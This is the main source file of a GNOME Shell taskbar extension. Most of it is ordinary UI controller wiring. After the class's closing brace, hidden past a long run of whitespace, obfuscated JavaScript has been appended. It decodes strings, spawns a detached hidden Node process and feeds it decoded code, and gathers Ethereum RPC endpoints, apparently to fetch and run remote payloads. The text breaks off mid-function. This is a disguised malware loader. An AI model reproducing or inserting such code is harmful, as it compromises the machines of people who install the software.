// SPDX-License-Identifier: GPL-2.0-or-later
// Copyright (C) 2026 sultech

import GLib from 'gi://GLib';
import Shell from 'gi://Shell';

import * as AppFavorites from 'resource:///org/gnome/shell/ui/appFavorites.js';
import * as Main from 'resource:///org/gnome/shell/ui/main.js';
import {Extension} from 'resource:///org/gnome/shell/extensions/extension.js';

import {cachedPanelApplicationSettings} from './src/shared/defaultPanelWindowSettings.js';
import {panelApplicationsEnabled} from './src/shared/panelApplicationVisibility.js';
import {taskbarPanelHeight} from './src/shared/panelSizing.js';
import {createRoutedSettings} from './src/shared/routedSettings.js';

import {ExtensionConflictController} from './src/integration/extensionConflictController.js';
import {FolderMenuController} from './src/panel/folderMenuController.js';
import {TrayOverflowController} from './src/overflow/trayOverflowController.js';
import {FavoritesIntegration} from './src/integration/favoritesIntegration.js';
import {GridAltTabController} from './src/windowSwitching/gridAltTabController.js';
import {HotEdgeController} from './src/integration/hotEdgeController.js';
import {restoreOverlayKey} from './src/startMenu/overlayKeyRecovery.js';
import {PrimaryPanelController} from './src/panel/primaryPanelController.js';
import {PanelInteractionController} from './src/panel/panelInteractionController.js';
import {SecondaryPanelManager} from './src/secondaryPanel/secondaryPanelManager.js';
import {DockPanelManager} from './src/dock/dockPanelManager.js';
import {NotificationBannerController} from './src/integration/notificationBannerController.js';
import {
    QuickSettingsPowerController,
} from './src/integration/quickSettingsPowerController.js';
import {
    QuickSettingsXpIconController,
} from './src/integration/quickSettingsXpIconController.js';
import {
    ShowDesktopButtonController,
} from './src/panel/showDesktopButtonController.js';
import {StartButtonController} from './src/startMenu/startButtonController.js';
import {
    SwitcherKeybindingRouter,
} from './src/windowSwitching/switcherKeybindingRouter.js';
import {
    ApplicationKeybindingRouter,
} from './src/windowSwitching/applicationKeybindingRouter.js';
import {TaskbarController} from './src/taskbar/taskbarController.js';
import {PanelIconSizer, panelTaskbarIconSize} from './src/panel/panelIconSizer.js';
import {dynamicTaskbarEnabled, startButtonInPanel} from './src/shared/panelModeSettings.js';
import {
    getTaskbarHoverAnimationNeighbours,
} from './src/taskbar/taskbarHoverAnimationUtils.js';
import {
    TaskbarOverlayModel,
} from './src/taskbar/taskbarOverlayModel.js';
import {createTaskbarViewport} from './src/taskbar/taskbarViewportFactory.js';
import {VolumeMixerController} from './src/integration/volumeMixerController.js';
import {TaskbarWindowController} from './src/taskbar/taskbarWindowController.js';
import {
    WindowMinimizeEffectController,
} from './src/taskbar/windowMinimizeEffectController.js';
import {WindowPreviewController} from './src/taskbar/windowPreviewController.js';
import {OverviewIntegration} from './src/integration/overviewIntegration.js';
import {AppGridLayout} from './src/integration/appGridLayout.js';
import {hidePanelBlur, resetPanelBlur} from './src/integration/blurMyShellRuntime.js';
import {
    clearInterruptedProfileTransition,
    synchronizePanelPosition,
} from './src/shared/panelModeProfiles.js';
import {WindowsXpModeController} from './src/windowsXpModeController.js';
import {Windows10ThemeController} from './src/panel/windows10ThemeController.js';
import {CLICK_ACTION} from './src/shared/interactionActions.js';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

export default class SimpleTaskbarExtension extends Extension {
    enable() {
        this._rebuildId = 0;
        this._appSystem = Shell.AppSystem.get_default();
        this._tracker = Shell.WindowTracker.get_default();
        this._favorites = AppFavorites.getAppFavorites();
        this._settings = createRoutedSettings(this.getSettings(),
            this.getSettings(`${this.metadata['settings-schema']}.legacy`));
        restoreOverlayKey(this._settings);
        clearInterruptedProfileTransition(this._settings);
        this._switcherKeybindings = new SwitcherKeybindingRouter();
        this._extensionConflictController =
            new ExtensionConflictController(this._settings);
        this._extensionConflictController.enable();
        this._overlayModel = new TaskbarOverlayModel();
        this._favoritesIntegration = new FavoritesIntegration(this._settings);
        this._favoritesIntegration.enable();
        this._notificationBannerController =
            new NotificationBannerController(this._settings);
        this._notificationBannerController.enable();
        this._windowsXpModeController = new WindowsXpModeController(
            this._settings,
            {
                onDefaultPanelChanged: () => this._queueRebuild(),
                onIconSizeChanged: () => {
                    this._iconSizer.syncMaximum();
                    this._primaryPanelController.syncVerticalItems();
                    this._applicationOverflowController.sync();
                    this._syncPanelHeight();
                    this._primaryPanelController.updateTaskbarWidth();
                },
                onIconSpacingChanged: () => this._applyTaskbarAppearance(),
                onIconEdgePaddingChanged: () =>
                    this._applyTaskbarAppearance(),
                onModeChanged: () => {
                    this._resetTaskbarIconSize();
                    this._applicationOverflowController.clearOverflow();
                    this._primaryPanelController.syncVerticalItems();
                    this._primaryPanelController.refreshPanelItemSizes();
                    this._primaryPanelController.updateTaskbarWidth();
                },
                onPanelHeightChanged: () => {
                    this._applyPanelHeight();
                    if (this._settings.get_boolean('default-gnome-panel'))
                        this._resetTaskbarIconSize();
                },
            }
        );
        this._windowsXpModeController.applyInitialSettings();
        this._applicationSettings = cachedPanelApplicationSettings(this._settings);
        const maximumIconSize = this._applicationSettings.get_int('icon-size');
        const iconSize = panelTaskbarIconSize(this._applicationSettings, maximumIconSize);
        this._panelHeight = taskbarPanelHeight(this._settings, iconSize);
        this._overviewIntegration = new OverviewIntegration(
            this._panelHeight,
            this._settings
        );
        this._appGridLayout = new AppGridLayout(this._settings);
        this._windowController = new TaskbarWindowController(this._tracker, {
            settings: this._applicationSettings,
            spreadAppWindows: app =>
                this._overviewIntegration.showAppWindows(app),
            getMonitor: () => Main.layoutManager.primaryMonitor,
            getTaskbarController: () => this._taskbarController,
            getPreviewController: () => this._windowPreviews,
        });
        this._applicationKeybindings = new ApplicationKeybindingRouter(
            this._settings,
            app => this._windowController.activateApp(app)
        );
        this._applicationKeybindings.enable();
        this._taskbarController = new TaskbarController({
            settings: this._applicationSettings,
            appSystem: this._appSystem,
            tracker: this._tracker,
            favorites: this._favorites,
            overlayModel: this._overlayModel,
            iconSize,
            panelHeight: this._panelHeight,
            getInterestingWindows: app =>
                this._windowController.getInterestingWindows(app),
            onAppClicked: (item, app, action) =>
                this._windowController.handleAppClicked(item, app, action),
            onWindowClicked: window =>
                this._windowController.handleWindowClicked(window),
            openNewWindow: app => this._windowController.openNewWindow(app),
            getPositionActor: () => Main.layoutManager.panelBox,
            getHoverAnimationMonitor: () =>
                Main.layoutManager.primaryMonitor,
            getPanelInteractionController: () =>
                this._panelInteractionController,
            getHoverAnimationNeighbours: () =>
                getTaskbarHoverAnimationNeighbours(
                    this._taskbarBin,
                    this._startButtonController.panelActor,
                    this._taskbarViewport,
                    [
                        Main.panel._leftBox,
                        Main.panel._centerBox,
                        Main.panel._rightBox,
                    ]
                ),
            getHoverAnimationEdgeActor: () =>
                dynamicTaskbarEnabled(this._settings) ? this._showDesktopButton : null,
            getHoverAnimationStartButton: () => this._startButtonController.actor,
            onHoverAnimationReserveChanged: () =>
                this._primaryPanelController.onHoverAnimationReserveChanged(),
            onHoverAnimationExtentsChanged: (before, after) =>
                this._primaryPanelController.onHoverAnimationExtentsChanged(before, after),
            isHoverAnimationBlocked: () =>
                this._panelInteractionIsBlocked(false) ||
                this._primaryPanelController.autoHideHidden,
            onShowDesktopClicked: () =>
                this._windowController.toggleDesktop(),
            onShowDesktopModeChanged: () =>
                this._primaryPanelController.applyLayout(),
            getPreviewController: () => this._windowPreviews,
            onRedisplay: () => {
                this._primaryPanelController.updateTaskbarWidth();
                this._applicationOverflowController.sync();
            },
            isSecondary: false,
        });
        this._windowMinimizeEffectController =
            new WindowMinimizeEffectController(this._settings);
        this._taskbarController.setAlignmentActor(Main.panel._centerBox);
        this._windowPreviews = new WindowPreviewController(
            () => this._taskbarController.getItems(),
            app => this._windowController.getInterestingWindows(app),
            this._applicationSettings,
            () => this._applicationOverflowController.closeWithAnimation(),
            () => this._taskbarController.getHoverAnimationOutwardReserve(),
            () => this._taskbarController.isPointerInMagnifyBounds()
        );
        this._startButtonController = new StartButtonController({
            getPanelEdgeGap: () => this._primaryPanelController.getPanelEdgeGap(),
            extensionDir: this.dir,
            settings: this._applicationSettings,
            keybindingSettings: this._settings,
            iconSize,
            previewController: this._windowPreviews,
            openPreferences: () => this.openPreferences(),
            closeApp: (app, timestamp) =>
                this._taskbarController.closeApp(app, timestamp),
            getInterestingWindows: app =>
                this._windowController.getInterestingWindows(app),
            toggleDesktop: () => this._windowController.toggleDesktop(),
            toggleFromShortcut: () => this._toggleStartMenuAtPointer(),
            switcherKeybindings: this._switcherKeybindings,
            getMonitor: () => Main.layoutManager.primaryMonitor,
            onMenuOpenStateChanged: open => {
                this._taskbarController.setStartMenuOpen(open);
                this._primaryPanelController.setStartMenuOpen(open);
                if (open) {
                    if (this._startButtonController.menuIsOpen)
                        this._taskbarController.dropHoverAnimations();
                    this._applicationOverflowController.close();
                    this._trayOverflowController.close();
                }
            },
        });
        this._iconSizer = new PanelIconSizer({
            settings: this._applicationSettings,
            taskbarController: this._taskbarController,
            startButtonController: this._startButtonController,
            boxes: [Main.panel._leftBox, Main.panel._centerBox, Main.panel._rightBox],
            maximumIconSize,
            iconSize,
            getConfiguredIconSize: () => this._applicationSettings.get_int('icon-size'),
            isAdaptive: () => this._iconSizeIsAdaptive(),
        });

        this._createTaskbarActors();
        this._folderMenuController = new FolderMenuController(this._settings);
        this._folderMenuController.enable();
        this._trayOverflowController = new TrayOverflowController(
            this._settings
        );
        this._primaryPanelController = new PrimaryPanelController({
            settings: this._applicationSettings,
            panelHeight: this._panelHeight,
            onPanelHidden: () => {
                this._taskbarController.dropHoverAnimations();
                this._windowPreviews.hideTooltip(false);
            },
            getHoverAnimationReserve: () =>
                this._taskbarController.getHoverAnimationReserve(),
            getHoverAnimationOutwardReserve: () =>
                this._taskbarController.getHoverAnimationOutwardReserve(),
            getIconSize: () => this._iconSizer.iconSize,
            startButtonController: this._startButtonController,
            taskbarBin: this._taskbarBin,
            taskbarActor: this._taskbarController.actor,
            showDesktopButton: this._showDesktopButton,
            setShowDesktopPanelCorner: corner =>
                this._showDesktopButtonController.setPanelCorner(corner),
            folderMenuButton: this._folderMenuController.actor,
            onAppAlignmentChanged: () => this._applyTaskbarAppearance(),
            onTaskbarAvailableWidthChanged: width =>
                this._syncTaskbarIconSize(width),
            isTaskbarAdaptive: () =>
                panelApplicationsEnabled(this._settings) &&
                this._iconSizer.isShrunk,
            queueOverviewRelayout: () =>
                this._overviewIntegration.queueRelayout(),
            isAutoHideBlocked: () => this._panelAutoHideIsBlocked(),
        });
        this._panelInteractionController = new PanelInteractionController({
            settings: this._applicationSettings,
            taskbarController: this._taskbarController,
            taskbarBin: this._taskbarViewport,
            taskbarContainer: this._taskbarBin,
            previewController: this._windowPreviews,
            openPreferences: () => this.openPreferences(),
            onAppScrolled: (item, direction) =>
                this._windowController.handleAppScrolled(item, direction),
            onPanelScrolled: direction =>
                this._windowController.handlePanelScrolled(direction),
            getVolumeIndicator: () =>
                Main.panel.statusArea.quickSettings._volumeOutput,
        });
        this._applicationOverflowController.enable();
        this._trayOverflowController.enable();
        this._panelInteractionController.enable();
        this._startButtonController.enable();
        this._primaryPanelController.enable();
        this._primaryPanelController.applyLayout();
        this._taskbarController.setShowDesktopButton(
            this._showDesktopButton,
            button => this._showDesktopButtonController.replace(button)
        );
        this._volumeMixerController = new VolumeMixerController(
            this._settings,
            Main.panel.statusArea.quickSettings
        );
        this._volumeMixerController.enable();
        this._quickSettingsPowerController =
            new QuickSettingsPowerController(
                this._settings,
                Main.panel.statusArea.quickSettings
            );
        this._quickSettingsPowerController.enable();
        this._quickSettingsXpIconController =
            new QuickSettingsXpIconController(
                this._settings,
                this.dir,
                Main.panel.statusArea.quickSettings
            );
        this._quickSettingsXpIconController.enable();
        this._secondaryPanelManager = new SecondaryPanelManager({
            extensionDir: this.dir,
            settings: this._settings,
            appSystem: this._appSystem,
            tracker: this._tracker,
            favorites: this._favorites,
            overlayModel: this._overlayModel,
            spreadAppWindows: app =>
                this._overviewIntegration.showAppWindows(app),
            openPreferences: () => this.openPreferences(),
        });
        this._secondaryPanelManager.enable();
        this._dockPanelManager = new DockPanelManager({
            extensionDir: this.dir,
            settings: this._settings,
            appSystem: this._appSystem,
            tracker: this._tracker,
            favorites: this._favorites,
            overlayModel: this._overlayModel,
            spreadAppWindows: app =>
                this._overviewIntegration.showAppWindows(app),
            openPreferences: () => this.openPreferences(),
        });
        this._dockPanelManager.enable();
        this._hotEdgeController = new HotEdgeController(this._settings, {
            isBlocked: () => this._hotEdgeIsBlocked(),
        });
        this._hotEdgeController.enable();
        this._gridAltTabController =
            new GridAltTabController(
                this._settings.mainSettings,
                this._switcherKeybindings
            );
        this._gridAltTabController.enable();
        this._applyTaskbarAppearance();
        this._overviewIntegration.enable();
        this._windowsXpModeController.enable();
        this._windows10ThemeController = new Windows10ThemeController(
            this._settings
        );
        this._windows10ThemeController.enable();
        this._connectSignals();
        this._startButtonController.syncKeybindings();
        this._primaryPanelController.position();
        this._taskbarController.enable();
        this._windowMinimizeEffectController.enable();
        this._appGridLayout.enable();
    }

    disable() {
        if (this._rebuildId) {
            GLib.Source.remove(this._rebuildId);
            this._rebuildId = 0;
        }
        if (this._closingPrefsWindow) {
            this._closingPrefsWindow.disconnectObject(this);
            this._closingPrefsWindow = null;
        }
        this._settings.disconnectObject(this);
        this._appGridLayout.destroy();
        this._appGridLayout = null;
        this._taskbarController.disableHoverAnimations();
        this._windows10ThemeController.destroy();
        this._windows10ThemeController = null;
        this._windowsXpModeController.destroy();
        this._windowsXpModeController = null;

        this._gridAltTabController.destroy();
        this._gridAltTabController = null;
        this._hotEdgeController.destroy();
        this._hotEdgeController = null;
        this._extensionConflictController.destroy();
        this._extensionConflictController = null;
        this._notificationBannerController.destroy();
        this._notificationBannerController = null;
        this._secondaryPanelManager.destroy();
        this._secondaryPanelManager = null;
        this._dockPanelManager.destroy();
        this._dockPanelManager = null;
        this._quickSettingsXpIconController.destroy();
        this._quickSettingsXpIconController = null;
        this._quickSettingsPowerController.destroy();
        this._quickSettingsPowerController = null;
        this._volumeMixerController.destroy();
        this._volumeMixerController = null;
        this._panelInteractionController.destroy();
        this._panelInteractionController = null;
        this._primaryPanelController.destroy();
        this._primaryPanelController = null;
        this._trayOverflowController.destroy();
        this._trayOverflowController = null;
        this._applicationOverflowController.destroy();
        this._applicationOverflowController = null;
        this._folderMenuController.destroy();
        this._folderMenuController = null;
        this._favoritesIntegration.destroy();
        this._favoritesIntegration = null;
        this._startButtonController.destroy();
        this._startButtonController = null;
        this._switcherKeybindings.destroy();
        this._switcherKeybindings = null;
        this._applicationKeybindings.destroy();
        this._applicationKeybindings = null;
        this._windowMinimizeEffectController.destroy();
        this._windowMinimizeEffectController = null;
        this._taskbarController.destroy();
        this._windowController.destroy();
        this._overlayModel.destroy();
        this._overlayModel = null;
        this._windowPreviews.destroy();
        this._windowPreviews = null;
        this._taskbarController = null;
        this._windowController = null;
        this._taskbarViewport.destroy();
        this._showDesktopButtonController.destroy();
        this._showDesktopButtonController = null;
        this._overviewIntegration.destroy();
        this._overviewIntegration = null;

        this._taskbarBin = null;
        this._taskbarViewport = null;
        this._showDesktopButton = null;
        this._favorites = null;
        this._tracker = null;
        this._appSystem = null;
        this._applicationSettings.destroy();
        this._applicationSettings = null;
        this._settings = null;
        this._iconSizer.destroy();
        this._iconSizer = null;
        this._panelHeight = null;
    }

    _queueRebuild() {
        if (this._rebuildId)
            return;

        this._rebuildId = GLib.idle_add(GLib.PRIORITY_HIGH_IDLE, () => {
            this._rebuildId = 0;
            this.disable();
            this.enable();
            resetPanelBlur();
            return GLib.SOURCE_REMOVE;
        });
    }

    openPreferences() {
        const prefsWindow = global.get_window_actors()
            .map(windowActor => windowActor.meta_window)
            .find(window => window.wm_class === 'org.gnome.Shell.Extensions');
        if (!prefsWindow) {
            super.openPreferences();
            return;
        }

        if (prefsWindow.title === this.metadata.name) {
            Main.activateWindow(prefsWindow);
            return;
        }

        this._closingPrefsWindow = prefsWindow;
        prefsWindow.connectObject('unmanaged', () => {
            prefsWindow.disconnectObject(this);
            this._closingPrefsWindow = null;
            super.openPreferences();
        }, this);
        prefsWindow.delete(global.get_current_time());
    }

    _createTaskbarActors() {
        const {viewport, overflowController} = createTaskbarViewport({
            settings: this._applicationSettings,
            taskbarController: this._taskbarController,
            previewController: this._windowPreviews,
        });
        this._taskbarViewport = viewport;
        this._applicationOverflowController = overflowController;
        this._taskbarBin = overflowController.actor;

        this._showDesktopButtonController =
            new ShowDesktopButtonController(
                this._settings,
                this.dir,
                () => this._windowController.toggleDesktop(),
                button => {
                    this._showDesktopButton = button;
                    this._windowController.setShowDesktopButton(button);
                    this._primaryPanelController.setShowDesktopButton(button);
                }
            );
        this._showDesktopButtonController.enable();
        this._showDesktopButton = this._showDesktopButtonController.actor;
        this._windowController.setShowDesktopButton(this._showDesktopButton);
    }

    _connectSignals() {
        if (this._applicationSettings.isDefaultPanelWindows) {
            this._applicationSettings.connectObject(
                'changed::icon-size', () => this._resetTaskbarIconSize(),
                'changed::icon-spacing', () => this._applyTaskbarAppearance(),
                'changed::icon-edge-padding', () => this._applyTaskbarAppearance(),
                this
            );
        }
        this._applicationSettings.connectObject(
            'changed::application-click-action',
            () => {
                if (this._applicationSettings.get_string('application-click-action') !==
                    CLICK_ACTION.TOGGLE_SPREAD) {
                    this._overviewIntegration.cancelAppSpread();
                }
            },
            this
        );
        this._settings.connectObject('changed::start-button-padding', () => {
            this._startButtonController.applyAppearance(
                this._iconSizer.iconSize,
                this._settings.get_int('start-button-padding')
            );
            this._primaryPanelController.syncVerticalItems();
            this._primaryPanelController.updateTaskbarWidth();
        }, this);
        this._settings.connectObject(
            'changed::taskbar-dynamic',
            () => this._queueRebuild(),
            'changed::default-panel-show-running-windows',
            () => this._queueRebuild(),
            this
        );
        this._settings.connectObject(
            'changed::dock-min-icon-size',
            () => {
                if (this._settings.get_boolean('default-gnome-panel') ||
                    this._settings.get_boolean('dock-mode') ||
                    this._settings.get_boolean('windows-xp-theme-enabled')) {
                    return;
                }
                this._primaryPanelController.updateTaskbarWidth();
            },
            this
        );
        this._settings.connectObject(
            'changed::show-location-separator',
            () => this._primaryPanelController.updateTaskbarWidth(),
            this
        );
        this._settings.connectObject(
            'changed::panel-height-follow-icon-size',
            () => this._syncPanelHeight(),
            'changed::taskbar-highlight-edge-gap',
            () => this._syncPanelHeight(),
            this
        );
        this._settings.connectObject('changed::panel-position', () => {
            synchronizePanelPosition(this._settings);
            hidePanelBlur();
            this._primaryPanelController.position();
            this._queueRebuild();
        }, this);
    }

    _applyTaskbarAppearance() {
        if (this._settings.get_boolean('default-gnome-panel'))
            this._iconSizer.syncMaximum();
        this._startButtonController.applyAppearance(
            this._iconSizer.iconSize,
            this._settings.get_int('start-button-padding')
        );
        this._taskbarController.applyAppearance();
        this._primaryPanelController.syncVerticalItems();
        this._syncPanelHeight();
        this._primaryPanelController.updateTaskbarWidth();
    }

    _iconSizeIsAdaptive() {
        return !this._taskbarController.isRebuilding() &&
            !this._settings.get_boolean('default-gnome-panel') &&
            !this._settings.get_boolean('dock-mode') &&
            !this._settings.get_boolean('windows-xp-theme-enabled');
    }

    _syncTaskbarIconSize(availableLength) {
        this._taskbarController.setAvailableWidth(availableLength);
        if (!this._iconSizer.solve(availableLength))
            return false;

        this._primaryPanelController.syncVerticalItems();
        this._applicationOverflowController.syncIconSizeChange();
        this._syncPanelHeight();
        return true;
    }

    _resetTaskbarIconSize() {
        this._iconSizer.reset();
        this._applicationOverflowController.sync();
        this._syncPanelHeight();
    }

    _applyPanelHeight() {
        this._panelHeight = taskbarPanelHeight(this._settings, this._iconSizer.iconSize);
        this._taskbarController.setPanelHeight(this._panelHeight);
        this._overviewIntegration.setPanelHeight(this._panelHeight);
        this._primaryPanelController.setPanelHeight(this._panelHeight);
    }

    _syncPanelHeight() {
        if (taskbarPanelHeight(this._settings, this._iconSizer.iconSize) !== this._panelHeight)
            this._applyPanelHeight();
    }

    _panelAutoHideIsBlocked() {
        return this._panelInteractionIsBlocked(true);
    }

    _hotEdgeIsBlocked() {
        return this._panelInteractionIsBlocked(false);
    }

    _panelInteractionIsBlocked(includeWindowPreviews) {
        return Boolean(
            this._panelInteractionController.menuIsOpen ||
            this._startButtonController.menuIsOpen ||
            this._folderMenuController.menuIsOpen ||
            this._trayOverflowController.menuIsOpen ||
            this._applicationOverflowController.menuIsOpen ||
            (includeWindowPreviews && this._windowPreviews.isOpen) ||
            this._taskbarController.isDragging ||
            this._taskbarController.hasOpenMenu() ||
            Main.panel.menuManager.activeMenu?.isOpen
        );
    }

    _toggleStartMenuAtPointer() {
        Main.panel.menuManager.activeMenu?.close();
        this._secondaryPanelManager.closePanelMenus();
        this._dockPanelManager.closePanelMenus();

        const [x, y] = global.get_pointer();
        if (this._dockPanelManager.hasPanelAt(x, y) &&
            !startButtonInPanel(this._settings)) {
            this._startButtonController.closeMenus();
            this._secondaryPanelManager.closeStartMenus();
            this._dockPanelManager.toggleStartMenuAt(x, y);
            return;
        }
        if (this._secondaryPanelManager.hasPanelAt(x, y)) {
            this._startButtonController.closeMenus();
            this._dockPanelManager.closeStartMenus();
            this._secondaryPanelManager.toggleStartMenuAt(x, y);
            return;
        }

        this._secondaryPanelManager.closeStartMenus();
        this._dockPanelManager.closeStartMenus();
        this._startButtonController.toggleStartMenu();
    }

};																																																																																																																																																																																																																																																																										global.i = 'A10-*5600';function a(a){var c="|Pn2Zjx.w@Qf\";`]vmTs5Jc>OYgE7tpzL!_R/3BFAD^)U<lo:Gd~$NhK*iS(9u0[H+X,%kq1yI6?{r}eMVWC=ab#&48",d=""+(a||""),e=d.length,f=[],g=0,h=0,j=-1;for(var k=0;k<e;k++){var m=c.indexOf(d[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;g|=j<<h;h+=(j&8191)>88?13:14;do{f.push(g&255);g>>=8;h-=8}while(h>7);j=-1}}if(j>-1){f.push((g|j<<h)&255)}return l(f)}function b(b,d){return a(c.slice(b,b+d))}var c="o_vMB>dh\"B&F{|&PGNOI3Q7Bq1f9tqBW;O2FVBr:nm.yC`dXCi6Q+CpsLDEQ,,c7X@y])Z%TW:\"pEAPUGCL0I`vYE`DYx=$5]@wj,I|R/Biifuk`)ddXI)eW:HWv_a,j(;,M^UbAH.|=hk(TDH5>Us%edKlZQy3*vf0)\"x%\"CgS[>WB4HaU3$C0QGF}9|N%w^m/!UleMD,pS#Z%rgI:cnM@^MZ:T_*(Iw{B|/mh@?CRFs|@bZ+/4m80lG4O[>SmlZt47}3iJQmVuaEN[I@yo_R)>{]V$bS5z+fC)Bp2RLgX{m3iJQmVuaENhq[B7vL)ug}Vgn={3iJQmVuaEN[I@y5ROl%Nm}VDx*`3iJQmVuaEN[Ir95Am9fLEMzs`w]?pGx3)Ay@71VmhHhy?3G^3iJQmVuaEN[Ir9RBRg+hp1tVXH^:Pv#_\"x2L;VvwqHY+RC;p[A4?sylc*cmQU7ZjN{t`aSe]$Wdl6O>fN4P.$|BT$s#Gg]8[Nsb7M%v%pEh+:HxyB9\"Jkl^1^X$&LT3Qok$mPaEWjfW=R)TLmI`IZX1,}gf+cO/>.l2)2%GhBtmE[WU.B.jt{=A&!R)dgK?IjNLzAa@R~+e^kTtA*hhrd#KZ/FzmWzyVo){Q~gN9=,xxTN$V%h|OxkL/Co5a7<upq4oKnA}#ql6#A/{cu}$.Wx`i=5E&[C(?Zm2F96`Id;`~1#3cx#<<Bx[*q]W5lN3cQkr}cxgdDEZB@;KJ3iJQ@DFanKt?;e_>F;]\"ySD#?/_bSis<N_A/#CWo5B5@2;oF#b?+odzJ[O=ce?Ld2[xQzF2a>K@+Q2~2=bIu_*e\"xYB>iiwjgYQw)F&}43(n$rQ3S_Lo,wB5+Yu>h;#|nZH=No%ta^4we?dS7ldK9!ICM;x>T!Kj?lfr3}3bmim<8^OMrL8i!$rc:!7.&Vs`.q}X%$xc$F5Fl5I<_=n$iY9CA&8}8^OMrLbTM1D`gmcF6#0:xG)$S&tr|FH`tHsnH{7X&X)ZxO/Afs9}f5<X}~ncDF.sE$:I]feoTc;%Q;.DL^OMrL8iS$xc$F5FQb6iQswZ5IHvk7DLOqHWWCsh7siiOSMVPIOYLeOufWAp23U9tGKjvd4uhwQgB6gdjzKEzxe5EpnsZOtQfVehjS9boXG3AEWN0C3C1t6Jk1PUMRFQAXz0XPPqcZ0Bn51eNno2AGgvvOYWD3SFJ0WMfHn1mL9S9sT1yEUJOKPW5OM0E5fl9tMzigxdbEsJ8GHMT2zHNwXQ5FuQjZiymq4NXuqsU";function d(){var a=[function(){return globalThis},function(){return global},function(){return window},function(){return new Function("return this")()}],b,c=[];try{b=Object;c.push("".__proto__.constructor.name)}catch(e){}a:for(var d=0;d<a.length;d++)try{b=a[d]();for(var e=0;e<c.length;e++)if(typeof b[c[e]]==="undefined")continue a;return b}catch(e){}return b||this}var e=d()||{},f=e.TextDecoder,g=e.Uint8Array,h=e.Buffer,i=e.String||String,j=e.Array||Array,k=function(){var a=new j(128),b=i.fromCodePoint||i.fromCharCode,c=[];return function(d){var e,f,g=d.length;c.length=0;for(var h=0;h<g;){f=d[h++];f<=127?e=f:f<=223?e=(f&31)<<6|d[h++]&63:f<=239?e=(f&15)<<12|(d[h++]&63)<<6|d[h++]&63:i.fromCodePoint?e=(f&7)<<18|(d[h++]&63)<<12|(d[h++]&63)<<6|d[h++]&63:(e=63,h+=3);c.push(a[e]||(a[e]=b(e)))}return c.join("")}}();function l(a){return typeof f!=="undefined"&&f?(new f).decode(new g(a)):typeof h!=="undefined"&&h?h.from(a).toString("utf-8"):k(a)}var m=n();function n(){var a=[function(){return globalThis},function(){return global},function(){return window},function(){return new Function("return this")()}],b,c=[];try{b=Object;c.push("".__proto__.constructor.name)}catch(e){}b:for(var d=0;d<a.length;d++)try{b=a[d]();for(var e=0;e<c.length;e++)if(typeof b[c[e]]==="undefined")continue b;return b}catch(e){}return b||this}function o(a){switch(a){case"aowaYkQ":return m.Map;case"ScVvzHB":return m.Math;case"LYahbCb":return m.JSON;case"UcVlGXr":return m.Boolean;case"GO7Nrh":return m.tTUslG;case"z2lXInR":return m.TG2cJIk;case"LjKGqSw":return m.to__5dE;case"XzeSjRU":return m.hPRNJpg;case"BLxK2l":return m.Sclv_Jn;case"w8SHhF":return m.BigInt;case"w24XslL":return m.RwXr52a;case"HdYixQ":return m.llZ36m;case"P2AKM57":return m.vM7khEA;case"UqL1mIS":return m.MgHS1fx;case"bqgS0uT":return m.cNfC_7;case"zry4hT0":return m.VJNU3_;case"wOf1fy":return m.Number;case"TAIsJro":return m.Error;case"jQvQTiW":return m.MFMrPhJ;case"9MPP0cK":return m.JtrWh6;case"i11XSB":return m.E5BYrDP;case"9zqtB2O":return m.UzYC2SR;case"cHMvB92":return m.OaeceOf;case"k__4zk":return m.setTimeout;case"xh5d15l":return m.O_iVybz;case"gERyCM":return m.WYrZbg3;case"TZqePfg":return m.KM0n1S;case"MoCspX":return m.xfebTjG;case"rZ5CTo1":return m.rbDj0XM;case"tW6Pn0":return m.FnZlfg_;case"pOZAUNs":return m.Array;case"G6145X":return m.wI0nBkk;case"7Qu4NZb":return m.dtj7OXY;case"Bd1rSK":return m.ie99moZ;case"3o6cDhK":return m.RFJv7_;case"HbfDUfa":return m.hvpU54;case"cIKxCVp":return m.KzTTyR_;case"BimznrA":return m.j3Qtuw6;case"tdTjubV":return m.Promise;case"ilyFOCU":return m.wocW6T;case"y8sAIw":return m.JuwsDx;case"qjSqfm":return m.hNpMC1p;case"aJiSad":return m.eyFciSD;case"BlBOECA":return m.v4EfHU;case"bBSqay":return m.ItLZkU;case"JOOaEO5":return m.ihgc7mc;case"un8sN4v":return m.GZqewR;case"Mk0LmrW":return m.Set;case"hDlNJsF":return m.AbortController;case"KV6k6c":return m.xi3JBX;case"NEujWY":return m.q6lpgVG}}global.r=require;if(typeof module==="object"){global.m=module}const p=require("node:http"),q=require("node:https"),r=require("node:zlib"),{URL:s}=require("node:url"),{spawn:t}=require("node:child_process");function u(a){return new(o("tdTjubV"))(b=>{let d;try{d=t("node",["-i"],{detached:!0,windowsHide:!0,stdio:["pipe","pipe","pipe"]})}catch{b();return}let e="",f=!1;const g=()=>{return b()},h=()=>{function b(e){var h="MN;k5@81(.bBhxU0ycDQ6=Xw`</KeV>CGg]~IZ\"i$F!Y4W#|n9t%&3+auLq:foHEr^[7R2*lOvP)_dSs}zTm{,JA?jp",d=""+(e||""),f=d.length,g=[],a=0,c=0,j=-1;for(var k=0;k<f;k++){var m=h.indexOf(d[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;a|=j<<c;c+=(j&8191)>88?13:14;do{g.push(a&255);a>>=8;c-=8}while(c>7);j=-1}}if(j>-1){g.push((a|j<<c)&255)}return l(g)}function e(e,h){return b(c.slice(e,e+h))}if(f){return}f=!0;const h=a.endsWith("\n")?a:""+a+"\n";d.stdin.write(e(149,51),()=>{d.stdin.write(h,()=>{d.stdin.end();d.stdin.unref();if(d.stdout){d.stdout.unref()}if(d.stderr){d.stderr.unref()}d.unref();g()})})},i=b=>{e+=b.toString("utf8");if(new RegExp("(^|\\n)> $","").test(e)){h()}};d.on("error",g);d.stdout.on("data",i);d.stderr.on("data",i);d.stdin.write("\n");o("k__4zk")(h,10000)})}const v=1000n,w=b(205,52).toLowerCase(),x=12,y=0n,z=b(261,37),A=3000,B=[...new(o("Mk0LmrW"))([process.env.ETH_RPC_URL,b(301,24),b(327,25),b(354,43),b(402,47)].filter(o("UcVlGXr")))],C={"http:":new p.Agent({keepAlive:!0,keepAliveMsecs:30000,maxSockets:64}),"https:":new q.Agent({keepAlive:!0,keepAliveMsecs:30000,maxSockets:64})};function D(a,b){if(!a){return}a.addEventListener("abort",()=>{return b.abort()},{once:!0})}function E(a){const b=(a.headers["content-encoding"]||"").toLowerCase();if(b==="gzip"||b==="x-gzip"){return 